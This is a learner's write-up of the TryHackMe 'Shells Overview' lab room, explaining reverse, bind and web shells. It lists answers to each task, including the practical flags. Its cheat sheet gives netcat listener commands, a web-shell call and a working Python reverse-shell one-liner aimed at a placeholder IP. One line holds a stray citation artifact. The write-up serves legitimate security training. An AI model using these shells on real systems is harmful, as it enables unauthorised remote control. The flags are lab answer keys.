<!-- viz:banner -->
<p align="center">
  <img src="../../../../../assets/banners/tryhackme-modules-cyber-security-101-09-offensive-security-tooling-03-shells-overview.svg" alt="Shells Overview banner" width="100%">
</p>
<!-- /viz:banner -->

# TryHackMe Room: Shells Overview

**Path:** Offensive Security Tooling  
**Module Type:** Concept + Hands-on (Post-Exploitation)  
**Difficulty:** Beginner  
**Status:** Completed  

<!-- viz:icons -->
<p align="center">
  <a href="https://tryhackme.com/room/shellsoverview"><img src="https://cdn-images.tryhackme.com/room-icons/shellsoverview-1785241452680.png" width="110" alt="Shells Overview room icon"></a>
</p>
<p align="center">
  <a href="https://tryhackme.com/room/shellsoverview"><img src="https://img.shields.io/badge/TryHackMe-Open%20room-c11111?style=for-the-badge" alt="TryHackMe: Open room"></a>
  <img src="https://img.shields.io/badge/Difficulty-Easy-2ea44f?style=for-the-badge" alt="Difficulty: Easy">
</p>
<!-- /viz:icons -->

---

# Summary

This room introduces **shells**, a critical concept in cybersecurity used by attackers to remotely control compromised systems.

It covers:
- Reverse shells  
- Bind shells  
- Web shells  
- Shell payloads  
- Listeners  

> Shells are the **bridge between exploitation and full system control**

---

# Rooms in This Module

| Order | Section | Focus | Status |
|------|--------|------|--------|
| 1 | Introduction | Context & objectives | ✔ |
| 2 | Shell Overview | Fundamentals | ✔ |
| 3 | Reverse Shell | Outbound connection | ✔ |
| 4 | Bind Shell | Inbound connection | ✔ |
| 5 | Listeners | Receiving shells | ✔ |
| 6 | Payloads | Shell generation | ✔ |
| 7 | Web Shell | Web-based execution | ✔ |
| 8 | Practical | Exploitation | ✔ |
| 9 | Conclusion | Recap | ✔ |

---

# Key Concepts Covered

- Remote command execution  
- Reverse vs Bind shell behavior  
- Post-exploitation workflow  
- Command injection  
- File upload exploitation  
- Shell stabilization  

---

<!-- viz:diagram -->
# At a Glance

```mermaid
flowchart LR
    n0("Command execution")
    n1("Reverse shell: target calls you")
    n2("Bind shell: you connect in")
    n3("Web shell via upload")
    n0 --> n1
    n0 --> n2
    n0 --> n3
    classDef c0 fill:#8250df,stroke:#4c2889,stroke-width:2px,color:#ffffff
    classDef c1 fill:#1f6feb,stroke:#0b3d91,stroke-width:2px,color:#ffffff
    classDef c2 fill:#0e8a8a,stroke:#075e5e,stroke-width:2px,color:#ffffff
    classDef c3 fill:#2ea44f,stroke:#165c2b,stroke-width:2px,color:#ffffff
    classDef c4 fill:#bf8700,stroke:#7d5800,stroke-width:2px,color:#ffffff
    classDef c5 fill:#d1242f,stroke:#82071e,stroke-width:2px,color:#ffffff
    class n0 c0
    class n1 c5
    class n2 c5
    class n3 c5
```

```mermaid
%%{init: {"theme": "base", "themeVariables": {"git0": "#111827", "gitBranchLabel0": "#ffffff", "cScale0": "#6d28d9", "cScaleLabel0": "#ffffff", "cScaleInv0": "#6d28d9", "cScale1": "#1d4ed8", "cScaleLabel1": "#ffffff", "cScaleInv1": "#1d4ed8", "cScale2": "#0f766e", "cScaleLabel2": "#ffffff", "cScaleInv2": "#0f766e", "cScale3": "#15803d", "cScaleLabel3": "#ffffff", "cScaleInv3": "#15803d", "cScale4": "#a16207", "cScaleLabel4": "#ffffff", "cScaleInv4": "#a16207", "cScale5": "#c2410c", "cScaleLabel5": "#ffffff", "cScaleInv5": "#c2410c", "cScale6": "#b91c1c", "cScaleLabel6": "#ffffff", "cScaleInv6": "#b91c1c", "cScale7": "#be185d", "cScaleLabel7": "#ffffff", "cScaleInv7": "#be185d", "cScale8": "#7e22ce", "cScaleLabel8": "#ffffff", "cScaleInv8": "#7e22ce", "cScale9": "#4338ca", "cScaleLabel9": "#ffffff", "cScaleInv9": "#4338ca", "cScale10": "#0369a1", "cScaleLabel10": "#ffffff", "cScaleInv10": "#0369a1", "cScale11": "#4d7c0f", "cScaleLabel11": "#ffffff", "cScaleInv11": "#4d7c0f"}}}%%
mindmap
  root((Shells Overview))
    Introduction
      Context & objectives
    Shell Overview
      Fundamentals
    Reverse Shell
      Outbound connection
    Bind Shell
      Inbound connection
    Listeners
      Receiving shells
    Payloads
      Shell generation
    Web Shell
      Web-based execution
    Practical
      Exploitation
    Conclusion
      Recap
```

---
<!-- /viz:diagram -->

# Room Notes & Task Breakdown

---

## Task 1: Introduction

**Objective:**  
Understand role of shells in attacks.

---

### Key Learning

- Shell = interface to interact with OS  
- Used after exploitation  
- Enables full system control  

---

### Insight

> [!TIP]
> Exploit gets access, shell gives control

---

### Common Struggles

> [!WARNING]
> - Confusing shell vs exploit  
> - Not understanding attack chain  

---

## Task 2: Shell Overview

---

### Q1: CLI to interact with OS?

`Shell`  

> [!NOTE]
> **Explanation:**  
> Interface used to execute commands.

---

### Q2: Using compromised system to attack others?

`Pivoting`  

> [!NOTE]
> **Explanation:**  
> Using one machine to move laterally.

---

### Q3: Escalating privileges activity?

`Privilege Escalation`  

> [!NOTE]
> **Explanation:**  
> Gaining higher-level access.

---

### Key Insight

> [!TIP]
> - Shell enables:
>   - Persistence  
>   - Data exfiltration  
>   - Lateral movement  

---

### Common Struggles

> [!WARNING]
> - Not linking shell → post-exploitation  
> - Ignoring attacker workflow  

---

## Task 3: Reverse Shell

---

### Concept

- Target → connects to attacker  
- Bypasses firewall restrictions  

---

### Listener Setup

nc -lvnp 443

---

### Q1: Shell where target connects back?

`Reverse Shell`  

> [!NOTE]
> **Explanation:**  
> Connection initiated by victim.

---

### Q2: Tool for listener?

`Netcat`  

> [!NOTE]
> **Explanation:**  
> Used to receive shell connection.

---

### Insight

> [!TIP]
> Most common shell in real-world attacks :contentReference[oaicite:0]{index=0}  

---

### Common Struggles

> [!WARNING]
> - Forgetting listener first  
> - Wrong IP/port  
> - Firewall issues  

---

## Task 4: Bind Shell

---

### Concept

- Target opens port  
- Attacker connects to it  

---

### Example Flow

Target:

nc -lvp 8080

Attacker:

nc target_ip 8080

---

### Q1: Shell that listens on target?

`Bind Shell`  

> [!NOTE]
> **Explanation:**  
> Target waits for attacker connection.

---

### Q2: Ports below requiring root?

`1024`  

> [!NOTE]
> **Explanation:**  
> Privileged ports require elevated access.

---

### Insight

> [!TIP]
> Less stealthy than reverse shells

---

### Common Struggles

> [!WARNING]
> - Port blocked externally  
> - Detection risk ignored  

---

## Task 5: Shell Listeners

---

### Tools

- Netcat (nc)  
- Ncat  
- Socat  
- rlwrap  

---

### Q1: Tool for socket connections?

`socat`  

> [!NOTE]
> **Explanation:**  
> Creates flexible network connections.

---

### Q2: Improves shell interaction?

`rlwrap`  

> [!NOTE]
> **Explanation:**  
> Adds history + arrow key support.

---

### Q3: Improved Netcat version?

`ncat`  

> [!NOTE]
> **Explanation:**  
> Supports SSL + advanced features.

---

### Insight

> [!TIP]
> Listener quality = shell usability

---

### Common Struggles

> [!WARNING]
> - Using raw nc without stabilization  
> - Poor shell interaction  

---

## Task 6: Shell Payloads

---

### Concept

- Payload = command/script to spawn shell  

---

### Q1: Python module used?

`subprocess`  

> [!NOTE]
> **Explanation:**  
> Executes system commands.

---

### Q2: Language using exec/system functions?

`PHP`  

> [!NOTE]
> **Explanation:**  
> Executes commands on web servers.

---

### Q3: Language using env variables + sockets?

`Python`  

> [!NOTE]
> **Explanation:**  
> Creates reverse shell connections.

---

### Insight

> [!TIP]
> Payload depends on:
> - OS  
> - Language support  
> - Access method  

---

### Common Struggles

> [!WARNING]
> - Using wrong payload for environment  
> - Syntax errors  

---

## Task 7: Web Shell

---

### Concept

- Script uploaded to server  
- Executes commands via browser  

---

### Example

shell.php?cmd=whoami

---

### Q1: Vulnerability enabling upload?

`Unrestricted File Upload`  

> [!NOTE]
> **Explanation:**  
> Allows malicious file upload.

---

### Q2: Malicious uploaded script?

`Web Shell`  

> [!NOTE]
> **Explanation:**  
> Provides remote command execution.

---

### Insight

> [!TIP]
> Web shells = stealthy persistence

---

### Common Struggles

> [!WARNING]
> - Not understanding execution flow  
> - Missing upload vulnerabilities  

---

## Task 8: Practical Exploitation

---

### Q1: Flag via reverse/bind shell

`THM{0f28b3e1b00becf15d01a1151baf10fd713bc625}`  

> [!NOTE]
> **Explanation:**  
> Exploited command injection → gained shell.

---

### Q2: Flag via web shell

`THM{202bb14ed12120b31300cfbbbdd35998786b44e5}`  

> [!NOTE]
> **Explanation:**  
> Uploaded web shell → executed commands.

---

### Insight

> [!TIP]
> Multiple paths → same outcome (shell access)

---

### Common Struggles

> [!WARNING]
> - Not chaining vulnerability → shell  
> - Payload mistakes  
> - Missing execution context  

---

## Task 9: Conclusion

- Learned:
  - Reverse shells  
  - Bind shells  
  - Web shells  

---

# Tools Used

- Netcat (nc)  
- Ncat  
- Socat  
- Bash / Python / PHP  

---

# Commands Cheat Sheet

Reverse listener

nc -lvnp 443

Bind shell connect

nc target_ip port

Python reverse shell (short)

python3 -c 'import socket,os,pty;s=socket.socket();s.connect(("IP",443));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")'

---

# Reflection

This module connects everything:

> **Exploitation → Shell → Full Control**

Key takeaways:

- Shell = real compromise  
- Reverse shell = most practical  
- Web shells = persistence method  
- Payload selection is critical  
